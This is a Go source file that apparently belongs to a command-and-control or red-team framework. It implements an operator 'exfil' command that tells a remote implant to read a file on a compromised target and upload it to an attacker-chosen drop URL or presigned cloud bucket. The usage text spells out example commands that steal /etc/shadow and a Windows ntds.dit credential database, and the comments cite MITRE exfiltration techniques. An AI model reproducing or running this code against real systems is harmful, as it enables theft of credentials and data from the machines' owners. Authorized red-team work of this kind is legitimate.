package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/url"
	"strings"
	"time"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/tui"
)

// exfilWirePayload mirrors pkg/command.exfilPayload — the rascal decodes exactly
// this shape. Kept as a local literal (not an imported type) so the controller
// has no build dependency on the rascal command package.
type exfilWirePayload struct {
	URL    string `json:"url"`
	File   string `json:"file"`
	Secret string `json:"secret,omitempty"`
	Name   string `json:"name,omitempty"`
	Seal   bool   `json:"seal"`
	UA     string `json:"ua,omitempty"`
	Host   string `json:"host,omitempty"`
	Proxy  string `json:"proxy,omitempty"`
	Method string `json:"method,omitempty"`
}

// runExfilCommand implements the controller side of the `exfil` peer command:
// it packs a small routing payload (drop URL + on-target file path + knobs) and
// ships it to the selected rascal, which reads the file ON THE TARGET and PUTs
// it — PSK-sealed by default — to the drop. The upload egresses from the TARGET
// (not the operator), out of band from the mesh. Pair it with an egress
// drop-sink (T1041) or a presigned cloud-bucket URL (T1567.002).
func runExfilCommand(args []string) {
	if len(args) == 0 || args[0] == "-h" || args[0] == "--help" {
		printExfilUsage()
		return
	}

	p := exfilWirePayload{Seal: true} // seal-by-default (P4/OpSec)
	var positional []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		next := func() string {
			if i+1 < len(args) {
				i++
				return args[i]
			}
			return ""
		}
		switch a {
		case "--secret":
			p.Secret = next()
		case "--name":
			p.Name = next()
		case "--ua":
			p.UA = next()
		case "--host":
			p.Host = next()
		case "--proxy":
			p.Proxy = next()
		case "--raw", "--no-seal":
			p.Seal = false
		case "--seal":
			p.Seal = true
		case "--post":
			p.Method = "POST"
		default:
			if strings.HasPrefix(a, "--secret=") {
				p.Secret = strings.TrimPrefix(a, "--secret=")
			} else if strings.HasPrefix(a, "--name=") {
				p.Name = strings.TrimPrefix(a, "--name=")
			} else if strings.HasPrefix(a, "--ua=") {
				p.UA = strings.TrimPrefix(a, "--ua=")
			} else if strings.HasPrefix(a, "--host=") {
				p.Host = strings.TrimPrefix(a, "--host=")
			} else if strings.HasPrefix(a, "--proxy=") {
				p.Proxy = strings.TrimPrefix(a, "--proxy=")
			} else if strings.HasPrefix(a, "--") {
				fmt.Println(tui.Err("exfil: unknown flag " + tui.Cmd(a)))
				return
			} else {
				positional = append(positional, a)
			}
		}
	}

	if len(positional) < 2 {
		fmt.Println(tui.Err("exfil: need a drop URL and a target file"))
		printExfilUsage()
		return
	}
	p.URL = positional[0]
	p.File = positional[1]

	u, err := url.Parse(p.URL)
	if err != nil || (u.Scheme != "https" && u.Scheme != "http") {
		fmt.Println(tui.Err("exfil: drop URL must be http(s): " + tui.Cmd(p.URL)))
		return
	}
	if u.Scheme == "http" {
		fmt.Println(tui.Warn("exfil: plaintext http drop — no TLS; use https unless this is a loopback test"))
	}
	if !p.Seal {
		fmt.Println(tui.Warn("exfil: --raw — the file is uploaded UNSEALED (plaintext on the wire and at rest on the drop)"))
	}

	// --- Peer selection ---
	mu.RLock()
	peer := selectedPeer
	mu.RUnlock()
	if peer == "" {
		fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
		return
	}

	blob, err := json.Marshal(p)
	if err != nil {
		fmt.Println(tui.Err("exfil: " + err.Error()))
		return
	}
	wire := "exfil " + base64.StdEncoding.EncodeToString(blob)

	// Audit: log the drop host + file + seal state, NEVER the secret (which is a
	// credential) or the presigned query string.
	label := fmt.Sprintf("exfil %s → %s%s [seal=%v]", p.File, u.Scheme+"://"+u.Host, u.EscapedPath(), p.Seal)
	if auditLog != nil {
		auditLog.Log(audit.EventCommandSent, peer, label, "")
	}
	recordLoudOp("exfil (out-of-band upload) of " + p.File + " → " + u.Host + " via " + peer)

	fmt.Printf("  %s⟳%s exfiltrating on %s...\n", tui.Yellow, tui.Reset, tui.Peer(peer))
	cmdID, err := client.Send("send", peer, wire)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	if cmdID == "" {
		return
	}
	resp, err := client.WaitAsync(cmdID, 90*time.Second)
	if err != nil {
		if err.Error() == "timeout" {
			fmt.Printf("  %s[%s]%s exfil sent. Result will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
		} else {
			fmt.Println(tui.Err(err.Error()))
		}
		return
	}
	if resp != "" {
		fmt.Println(resp)
		if auditLog != nil {
			detail := resp
			if len(detail) > 512 {
				detail = detail[:512] + "..."
			}
			auditLog.Log(audit.EventCommandResult, peer, label, detail)
		}
	}
}

func printExfilUsage() {
	fmt.Printf("  %sUsage:%s exfil <drop-url> <target-file> [flags]\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %sFlags:%s --secret <s> (X-Egress-Auth)  --name <obj>  --raw|--no-seal  --ua <s>  --host <sni>  --proxy <url>  --post\n", tui.Yellow, tui.Reset)
	fmt.Printf("  %se.g.  exfil https://drop.example.com/u /etc/shadow --secret $DROP_KEY%s\n", tui.Gray, tui.Reset)
	fmt.Printf("        exfil 'https://bucket.s3.amazonaws.com/loot?X-Amz-Signature=…' 'C:\\Users\\v\\ntds.dit'  %s(presigned bucket → zero infra)%s\n", tui.Gray, tui.Reset)
	fmt.Printf("  %sThe file is read + uploaded ON THE TARGET (out of band from the mesh); sealed with the engagement PSK by default.%s\n", tui.Gray, tui.Reset)
}
